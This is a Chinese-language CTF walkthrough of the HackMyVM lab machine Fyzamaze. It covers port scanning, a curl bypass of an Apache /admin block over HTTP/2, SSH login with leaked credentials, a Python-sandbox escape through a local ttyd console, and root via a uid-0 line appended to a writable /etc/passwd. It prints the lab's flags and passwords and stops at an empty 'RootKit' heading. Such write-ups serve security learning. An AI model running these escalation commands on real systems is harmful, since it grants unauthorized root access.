+++
date = '2026-12-18T18:01:18+08:00'
draft = true
title = '[HMV]Fyzamaze渗透记录'
+++

![](https://hackmyvm.eu/static/images/vm/fyzamaze.png)

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.38

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ sudo arp-scan -l
[sudo] kali 的密码：
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.38     00:0c:29:b7:8d:ba       VMware, Inc.
10.10.10.254    00:50:56:ed:44:c5       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.977 seconds (129.49 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ nmap -Pn -sT --min-rate 10000 -p- 10.10.10.38
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 18:19 +0800
Nmap scan report for 10.10.10.38
Host is up (0.00016s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https

Nmap done: 1 IP address (1 host up) scanned in 1.86 seconds
```

详细扫描, 发现80和443使用的是Werkzeug服务器, 是运行在python上的简易服务器, 通常用于本地开发和调试

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ nmap -Pn -sT -sV -sC -O -p22,80,443,1 10.10.10.38
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 18:19 +0800
Nmap scan report for 10.10.10.38
Host is up (0.00038s latency).

PORT    STATE  SERVICE  VERSION
1/tcp   closed tcpmux
22/tcp  open   ssh      OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp  open   http     Werkzeug httpd 3.1.9 (Python 3.13.5)
|_http-server-header: Werkzeug/3.1.9 Python/3.13.5
|_http-title: AmazeCTF - Home
443/tcp open   ssl/http Werkzeug httpd 3.1.9 (Python 3.13.5)
|_http-title: AmazeCTF - Home
| tls-alpn:
|   http/1.1
|_  h2
| ssl-cert: Subject: commonName=192.168.124.132/organizationName=AmazeCTF/stateOrProvinceName=State/countryName=US
| Not valid before: 2026-10-24T09:39:28
|_Not valid after:  2027-10-24T09:39:28
|_http-server-header: Werkzeug/3.1.9 Python/3.13.5
|_ssl-date: TLS randomness does not represent time
MAC Address: 00:0C:29:B7:8D:BA (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/18%OT=22%CT=1%CU=41279%PV=Y%DS=1%DC=D%G=Y%M=000C29
OS:%TM=6B2508D9%P=x86_64-pc-linux-gnu)SEQ(SP=103%GCD=1%ISR=10D%TI=Z%CI=Z%TS
OS:=21)SEQ(SP=104%GCD=1%ISR=10B%TI=Z%CI=Z%TS=21)SEQ(SP=105%GCD=1%ISR=10A%TI
OS:=Z%CI=Z%TS=21)SEQ(SP=FE%GCD=1%ISR=106%TI=Z%CI=Z%II=I%TS=21)SEQ(SP=FF%GCD
OS:=1%ISR=10E%TI=Z%CI=Z%TS=21)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT1
OS:1NW7%O4=M5B4ST11NW7%O5=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=FE88%W2=FE88%W3=FE
OS:88%W4=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M5B4NNSNW7%CC=Y%Q=
OS:)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W
OS:=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%R
OS:D=B1C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%
OS:DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%U
OS:N=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.84 seconds
```

漏洞扫描, 没有收获

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ nmap -Pn --script=vuln -p22,80,443 10.10.10.38
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 18:21 +0800
Nmap scan report for 10.10.10.38
Host is up (0.00041s latency).

PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
|_http-csrf: Couldn't find any CSRF vulnerabilities.
| http-fileupload-exploiter: 
|   
|_    Couldn't find a file-type field.
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
443/tcp open  https
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-fileupload-exploiter: 
|   
|_    Couldn't find a file-type field.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
MAC Address: 00:0C:29:B7:8D:BA (VMware)

Nmap done: 1 IP address (1 host up) scanned in 32.72 seconds
```

## Web渗透

访问80端口

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Fyzamaze/80%E7%AB%AF%E5%8F%A3.avif)

进入login面板, 尝试了常见的sql注入和弱口令, 没有成功

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Fyzamaze/login%E9%9D%A2%E6%9D%BF.avif)

目录爆破

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ gobuster dir -u http://10.10.10.38/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,zip,sql,bak,gz,html.htm -t 25
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.10.10.38/
[+] Method:                  GET
[+] Threads:                 25
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              html.htm,txt,zip,sql,bak,gz
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
login                (Status: 200) [Size: 2999]
admin                (Status: 403) [Size: 316]
server-status        (Status: 403) [Size: 316]
Progress: 1543906 / 1543906 (100.00%)
===============================================================
Finished
===============================================================
```

访问/admin, 却返回了Apache的403页面, 说明该网站有可能使用Apache作为反向代理, PythonWeb后端, 并且这个请求是被Apache拦截的

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Fyzamaze/Apache403.avif)

测试发现Apache对/admin的访问仅对HTTP/1.1有效, 可以使用HTTP2进行访问  
注意需要使用`--http2-prior-knowledge`跳过协商, 不然服务器会退回到HTTP/1.1

```shell
curl --http2-prior-knowledge  https://10.10.10.38/admin -k -s
```

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>CTF Operation Report - Admin Dashboard</title>
    <style>
        body { font-family: 'Courier New', Courier, monospace; background-color: #1e1e1e; color: #d4d4d4; display: flex; justify-content: center; align-items: center; min-height: 100vh; margin: 0; }
        .report-box { background: #252526; padding: 40px; border-radius: 6px; box-shadow: 0 4px 15px rgba(0,0,0,0.5); width: 650px; border: 1px solid #3c3c3c; }
        h1 { color: #4ec9b0; text-align: center; font-size: 20px; margin-bottom: 20px; border-bottom: 1px solid #3c3c3c; padding-bottom: 10px; }
        .section { margin-bottom: 20px; }
        .section-title { font-weight: bold; color: #569cd6; margin-bottom: 5px; font-size: 13px; text-transform: uppercase; letter-spacing: 1px; }
        .code-block { background: #1e1e1e; padding: 10px; border-radius: 4px; border: 1px solid #333; font-size: 13px; color: #ce9178; line-height: 1.4; }
        .credentials { background: #2d2d2d; border-left: 4px solid #4ec9b0; padding: 15px; margin-top: 20px; font-size: 14px; }
        .credentials span { color: #dcdcaa; font-weight: bold; }
    </style>
</head>
<body>
    <div class="report-box">
        <h1>[SECURITY ASSESSMENT REPORT] H2.CL DESYNC</h1>

        <div class="section">
            <div class="section-title">1. Target Architecture Overview</div>
            <div class="code-block">
                Target Hostname: AMAZE-NIX02<br>
                Frontend Proxy: Apache (HTTP/2 h2/h2c support)<br>
                Backend Server: Python Werkzeug (HTTP/1.1)
            </div>
        </div>

        <div class="section">
            <div class="section-title">2. Exploitation Execution Summary</div>
            <div class="code-block">
                Vulnerability Class: HTTP/2 Request Smuggling (H2.CL)<br>
                Access Method: Bypassed /admin Proxy Restriction via Desync Payload<br>
                Execution State: Smuggled internal request successfully processed by backend.
            </div>
        </div>

        <div class="section">
            <div class="section-title">3. Retrieved Privileged Credentials</div>
            <div class="credentials">
                Username: <span>peeker</span><br>
                Password: <span>PeakPeeking#cherrypickin'</span>
            </div>
        </div>
    </div>
</body>
</html>
```

得到用户名`peeker`, 密码`PeakPeeking#cherrypickin'`, 注意密码末尾有一个单引号

使用该凭据登录/login, 然而还是无法登录

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Fyzamaze/%E6%97%A0%E6%B3%95%E7%99%BB%E5%BD%95.avif)

那会不会是SSH的凭据?

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ ssh peeker@10.10.10.38       
The authenticity of host '10.10.10.38 (10.10.10.38)' can't be established.
ED25519 key fingerprint is: SHA256:8Kv1pIelObhOExGJES8y5Q5bwffWAThono2BuWMfxys
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.10.10.38' (ED25519) to the list of known hosts.
peeker@10.10.10.38's password: 
Linux amaze 6.12.113+deb13-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.12.113-1 (2026-10-15) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Tue Dec  8 13:34:16 2026 from 192.168.1.16
peeker@amaze:~$ ls
user.txt
peeker@amaze:~$ cat user.txt 
USER{4f168412ed33725ac2d882ba02f8811e8247e4e7974026994cfa2ec97dd2972d}
```

登录成功, 获得UserFlag

## 权限提升

### passwd提权

查看passwd, 发现它属主和属组居然是www-data

```shell
peeker@amaze:~$ ls -lh /etc/passwd /etc/shadow
-rw-r--r-- 1 www-data www-data 1.3K Oct 24 11:41 /etc/passwd
-rw-r----- 1 root     shadow    823 Dec  8 13:22 /etc/shadow
```

查看所有用户为www-data的进程

```shell
peeker@amaze:~$ ps aux | grep www-data
www-data    1117  0.0  0.0   1568  1100 ?        Ss   05:17   0:00 /usr/local/bin/ttyd -W -i 127.0.0.1 -p 7681 -t theme {background:#1e1e1e} /var/opt/hardening
www-data    1406  1.1  0.8 1431256 17056 ?       Sl   05:32   1:03 /usr/sbin/apache2 -k start
www-data    1407  1.3  0.8 1431152 16544 ?       Sl   05:32   1:11 /usr/sbin/apache2 -k start
peeker      1891  0.0  0.1   6520  2292 pts/0    S+   07:04   0:00 grep www-data
```

注意到ttyd在本地7681端口上开放了服务, 且启动的是/var/opt/hardening, 不是默认的BASH

> ttyd 是一个命令行工具，用于通过网页共享终端。它能在浏览器中提供一个完整的终端界面，让你远程访问或共享命令行会话

使用SSH隧道穿透内网服务

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ ssh -L 8080:127.0.0.1:7681 peeker@10.10.10.38
```

攻击机访问`http://127.0.0.1:8080/`即可看到终端界面, 注意到标题提示这是一个Python沙盒环境

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Fyzamaze/ttyd.avif)

尝试启动一个bash, 成功, 且为www-data用户

```python
>>> import os
>>> os.system("/bin/bash")
www-data@amaze:/var/opt$
```

生成密码哈希

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ openssl passwd pieyue     
$1$paYUbNij$2FC6TEz/4fEaxauXBi74r.
```

追加写入passwd文件

```shell
www-data@amaze:/var/opt$ cp /etc/passwd /tmp    # 先备份
www-data@amaze:/var/opt$ echo 'pieyue:$1$paYUbNij$2FC6TEz/4fEaxauXBi74r.:0:0:pieyue:/root:/bin/bash' >> /etc/passwd
```

现在切换到pieyue用户即可获得root权限, 密码与用户名一致

```shell
peeker@amaze:/var/opt$ su pieyue
Password: 
root@amaze:/var/opt# whoami
root
root@amaze:/var/opt# id
uid=0(root) gid=0(root) groups=0(root)
```

查看rootflag

```shell
root@amaze:/var/opt# cd /root; ls -a
.  ..  .bash_history  .bashrc  .local  .profile  root.txt  .ssh
root@amaze:~# cat root.txt 
No sh!t Otchumyelov, root isn't here. go screw yourself
- RSK
```

这是个假的flag, 我们继续找  
进入/var/www/html中, 发现rant.txt.bak

```shell
root@amaze:/var/www/html# ls -lah
total 620K
drwx------ 2 www-data www-data 4.0K Oct 24 12:10 .
drwxr-xr-x 3 root     root     4.0K Oct 23 10:29 ..
-rw-r--r-- 1 root     root      11K Oct 23 10:29 index.html
-rw-rw-r-- 1 root     root      155 Oct 24 12:10 rant.txt.bak
-rwxr-xr-x 1 root     root     594K Oct 24 11:22 rsync
```

```text
So you've found it, you happy with yourself?
You nosy little f-

I told you not to look.
You're scarred, I told you wouldn't get far.

GET OUT OF MY HOUSE
```

这里也没有flag  

### RootKit绕过
